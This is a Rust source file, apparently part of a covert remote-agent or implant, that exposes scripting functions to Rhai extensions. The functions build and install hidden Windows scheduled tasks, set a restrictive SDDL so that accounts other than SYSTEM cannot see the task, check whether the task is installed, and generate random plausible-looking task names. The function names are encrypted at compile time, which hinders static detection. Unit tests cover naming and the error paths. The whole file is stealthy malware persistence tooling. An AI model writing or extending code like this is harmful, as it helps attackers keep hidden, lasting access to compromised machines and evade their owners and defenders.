// src/agent/scripting/tasksched.rs
//
//: ShadowScheduler-style hidden scheduled task
// helpers + persistence naming randomization, exposed to Rhai extensions:
// internal_task_xml_hidden(command) -> Task Scheduler 2.0 XML string
// internal_taskscheduler_hidden(name, xml) -> "OK: ..." | "Error: ..."
// internal_taskscheduler_query(name) -> "installed" | "not-installed" | "error: ..."
// internal_persist_name() -> random plausible task name
// internal_persist_name_seeded(seed) -> deterministic name (testing)
//
// The hidden task uses COM ITaskService on MSVC builds (with a restrictive
// SDDL so non-SYSTEM enumeration cannot see it) and falls back to
// `schtasks /create /xml` on MinGW - see persistence/windows.rs for the
// honest capability difference.

use crate::strcrypt_rt;
use strcrypt::aes_str;
use rhai::Engine;

pub fn register(engine: &mut Engine) {
    engine.register_fn(&aes_str!("internal_task_xml_hidden"), |command: &str| -> String {
        crate::agent::persistence::build_shadow_task_xml(command)
    });

    engine.register_fn(
        &aes_str!("internal_taskscheduler_hidden"),
        |task_name: &str, xml: &str| -> String {
            match crate::agent::persistence::install_shadow_task_xml(task_name, xml, true) {
                Ok(msg) => format!("{} {}", aes_str!("OK:"), msg),
                Err(e) => format!("{} {}", aes_str!("Error:"), e),
            }
        },
    );

    engine.register_fn(
        &aes_str!("internal_taskscheduler_query"),
        |task_name: &str| -> String {
            match crate::agent::persistence::task_installed(task_name) {
                Ok(true) => aes_str!("installed"),
                Ok(false) => aes_str!("not-installed"),
                Err(e) => format!("{} {}", aes_str!("error:"), e),
            }
        },
    );

    engine.register_fn(&aes_str!("internal_persist_name"), || -> String {
        crate::agent::persistence::naming::generate()
    });

    engine.register_fn(
        &aes_str!("internal_persist_name_seeded"),
        |seed: i64| -> String {
            crate::agent::persistence::naming::generate_seeded(seed as u64)
        },
    );
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn helpers_are_registered() {
        let engine = {
            let mut e = Engine::new();
            register(&mut e);
            e
        };
        // Deterministic naming through the Rhai surface.
        let a: String = engine
            .eval("internal_persist_name_seeded(7)")
            .expect("seeded name must eval");
        let b: String = engine
            .eval("internal_persist_name_seeded(7)")
            .expect("seeded name must eval");
        assert_eq!(a, b);
        assert!(crate::agent::persistence::naming::is_valid_name(&a));

        // XML builder through the Rhai surface.
        let xml: String = engine
            .eval(r#"internal_task_xml_hidden("C:\\tmp\\agent.exe")"#)
            .expect("xml helper must eval");
        assert!(xml.contains("<Hidden>true</Hidden>"));
        assert!(xml.contains(r"C:\Program Files") == false); // sanity: no injection of stray content
        assert!(xml.contains(r"C:\tmp\agent.exe"));
    }

    #[cfg(not(target_os = "windows"))]
    #[test]
    fn hidden_task_helper_is_honest_error_on_linux() {
        let mut engine = Engine::new();
        register(&mut engine);
        let r: String = engine
            .eval(r#"internal_taskscheduler_hidden("TestTask", "<Task/>")"#)
            .expect("must return a string");
        assert!(r.starts_with("Error:"), "got: {r}");
        let q: String = engine
            .eval(r#"internal_taskscheduler_query("TestTask")"#)
            .expect("must return a string");
        assert!(q.starts_with("error:"), "got: {q}");
    }
}
